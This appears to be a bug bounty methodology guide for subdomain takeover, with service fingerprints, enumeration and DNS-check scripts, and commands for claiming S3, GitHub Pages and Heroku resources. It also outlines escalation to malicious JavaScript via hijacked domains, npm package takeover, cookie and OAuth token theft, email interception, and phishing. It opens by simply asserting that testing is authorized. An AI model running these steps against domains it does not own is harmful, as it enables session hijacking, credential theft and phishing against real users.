# Subdomain Takeover — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Dangling CNAME** — CNAME points to deprovisioned service (S3, Heroku, Azure, etc.)
2. **Dangling NS** — NS record points to nameserver attacker can register
3. **Dangling MX** — MX record points to deprovisioned mail service
4. **Expired Domain** — CNAME or NS points to expired/available domain
5. **Cloud Service Deprovisioned** — S3 bucket, Azure blob, GCP storage deleted but DNS remains
6. **GitHub Pages** — CNAME to `username.github.io` where repo is deleted
7. **Heroku** — CNAME to `app.herokuapp.com` where app is deleted
8. **Shopify** — CNAME to `shops.myshopify.com` where store is unclaimed
9. **Broken Link Hijacking** — External resources (JS, CSS, images) from expired domains

## Vulnerable Services

### High Confidence (Exploitable)
```
# AWS S3
CNAME → bucket.s3.amazonaws.com → "NoSuchBucket"
# Claim: Create S3 bucket with same name

# GitHub Pages
CNAME → org.github.io → 404
# Claim: Create repo with matching org/name

# Heroku
CNAME → app.herokuapp.com → "No such app"
# Claim: Create Heroku app with same name

# Azure (various)
CNAME → app.azurewebsites.net → NXDOMAIN
CNAME → app.cloudapp.azure.com → NXDOMAIN
CNAME → app.blob.core.windows.net → "BlobNotFound"
CNAME → app.trafficmanager.net → NXDOMAIN
# Claim: Create matching Azure resource

# Shopify
CNAME → shops.myshopify.com → "Sorry, this shop is currently unavailable"
# Claim: Create Shopify store and add custom domain

# Pantheon
CNAME → app.pantheonsite.io → 404
# Claim: Create site on Pantheon

# Surge.sh
CNAME → app.surge.sh → "project not found"
# Claim: `surge --domain app.surge.sh`

# Fastly
CNAME → app.global.fastly.net → "Fastly error: unknown domain"
# Claim: Configure domain in Fastly
```

### Medium Confidence (Service-Dependent)
```
# Zendesk
CNAME → support.zendesk.com → may require verification

# Unbounce
CNAME → unbouncepages.com → "The requested URL was not found"

# Cargo Collective
CNAME → subdomain.cargocollective.com

# WordPress.com
CNAME → subdomain.wordpress.com → available if name not taken

# Tumblr
CNAME → domains.tumblr.com → "There's nothing here"
```

## Testing Methodology

### Step 1: Enumerate Subdomains
```bash
# Passive enumeration
subfinder -d target.com -all -o subs.txt
amass enum -passive -d target.com -o subs_amass.txt
assetfinder --subs-only target.com >> subs.txt

# Certificate transparency
curl "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u

# DNS brute force
puredns bruteforce wordlist.txt target.com -r resolvers.txt

# Combine and deduplicate
cat subs*.txt | sort -u > all_subs.txt
```

### Step 2: Check DNS Records
```bash
# Check CNAME records
while read sub; do
  cname=$(dig +short CNAME "$sub" | head -1)
  if [ -n "$cname" ]; then
    echo "$sub → $cname"
  fi
done < all_subs.txt

# Check for NXDOMAIN (dangling)
while read sub; do
  result=$(dig +short "$sub")
  if [ -z "$result" ]; then
    echo "NXDOMAIN: $sub"
  fi
done < all_subs.txt
```

### Step 3: Identify Takeover Candidates
```bash
# Automated tools
subjack -w all_subs.txt -t 100 -o takeovers.txt
nuclei -l all_subs.txt -t takeovers/

# Manual verification
# For each dangling CNAME:
# 1. Check if the target service is claimable
# 2. Verify CNAME still exists: dig CNAME subdomain.target.com
# 3. Check service response: curl -I http://subdomain.target.com
# 4. Look for takeover fingerprints (404, NoSuchBucket, etc.)
```

### Step 4: Claim Subdomain
```
# IMPORTANT: Only claim if you can prove ownership without harm
# Create minimal PoC page (not phishing, not malicious)

# S3 example:
aws s3 mb s3://BUCKET_NAME
echo "<h1>Subdomain Takeover PoC - [Your Handle]</h1>" > index.html
aws s3 cp index.html s3://BUCKET_NAME/index.html --acl public-read
aws s3 website s3://BUCKET_NAME --index-document index.html

# GitHub Pages:
# Create repo → Add CNAME file with subdomain → Enable Pages

# Heroku:
heroku create APP_NAME
# Add custom domain: heroku domains:add subdomain.target.com
```

### Step 5: Second-Order Takeovers

**Broken link hijacking:**
```
# Find JS/CSS loaded from expired external domains
# Target loads: <script src="https://expired-cdn.com/app.js">
# Register expired-cdn.com → serve malicious JS → stored XSS on target

# Check S3 bucket references in source
grep -roh 's3\.amazonaws\.com/[a-zA-Z0-9-]*' source.html
# Try to create any non-existent buckets
```

**NPM package takeover:**
```
# If target's JS loads from unpkg.com/package-name
# And package is unpublished
# Publish package with same name → code execution on target
```

**MX record takeover:**
```
# If MX record points to deprovisioned service
# Claim the mail service → receive emails for target domain
# Password resets, sensitive communications
```

### Step 6: Impact Demonstration

**Cookie theft via subdomain takeover:**
```
# If target sets cookies on .target.com (domain-scoped)
# Takeover sub.target.com → read all .target.com cookies
# Session hijack for any authenticated user visiting the subdomain
```

**Authentication bypass:**
```
# If SSO/OAuth trusts *.target.com as redirect_uri
# Takeover sub.target.com → use as OAuth redirect
# Steal authentication tokens
```

**Content injection:**
```
# Serve phishing page on legitimate subdomain
# High trust score → effective phishing
# host malicious content under target's domain
```

## NS Takeover (High Impact)
```
# If NS record points to nameserver attacker can register:
# dig NS target.com → ns1.expired-provider.com
# Register expired-provider.com
# Control ALL DNS for target.com
# Redirect any subdomain, intercept all email
```

## References
- 41 subdomain takeover writeups catalogued from bug bounty reports
- S3 bucket takeover patterns
- GitHub Pages, Heroku, Azure takeover chains
- Broken link hijacking to stored XSS
- NS delegation takeover for full domain control
